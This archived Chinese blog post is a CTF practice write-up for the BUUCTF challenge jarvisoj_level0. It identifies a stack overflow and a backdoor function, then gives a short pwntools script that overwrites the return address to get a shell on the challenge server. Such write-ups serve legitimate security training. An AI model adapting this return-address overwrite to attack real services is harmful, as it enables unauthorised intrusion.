---
title: buuctf-日常练习
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/55
published_at: '2022-03-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- 练习
summary: 'jarvisoj_level0 发现只开了NX 使用IDA反编译，发现有溢出点，也有后门函数 是个白给题， from pwn import * #p = process(''./level0'') p = remote (''node4.buuoj.cn'',26348)
  binsh = 0x400596 payload =...'
license: 版权归原作者所有
content_hash: sha256:dc4bbd2307287d55cbce5227281302a6476aea2438dc18c90f103b8bbb195316
---

> **原文标题**：buuctf-日常练习
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/55>
> **发布日期**：2022-03-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-02-01，文中内容可能已过时。

## jarvisoj_level0

[![checksec](http://blog.shenghuo2.top/usr/uploads/2022/03/912521488.png)](http://blog.shenghuo2.top/usr/uploads/2022/03/912521488.png?size=large)

发现只开了NX

使用IDA反编译，发现有溢出点，也有后门函数

是个白给题，

```
from pwn import *
#p = process('./level0')
p = remote ('node4.buuoj.cn',26348)
binsh = 0x400596
payload = 'A'*0x88 + p64(binsh)
p.sendline(payload)
p.interactive()
```

[![getflag](http://blog.shenghuo2.top/usr/uploads/2022/03/2292149590.png)](http://blog.shenghuo2.top/usr/uploads/2022/03/2292149590.png?size=large)
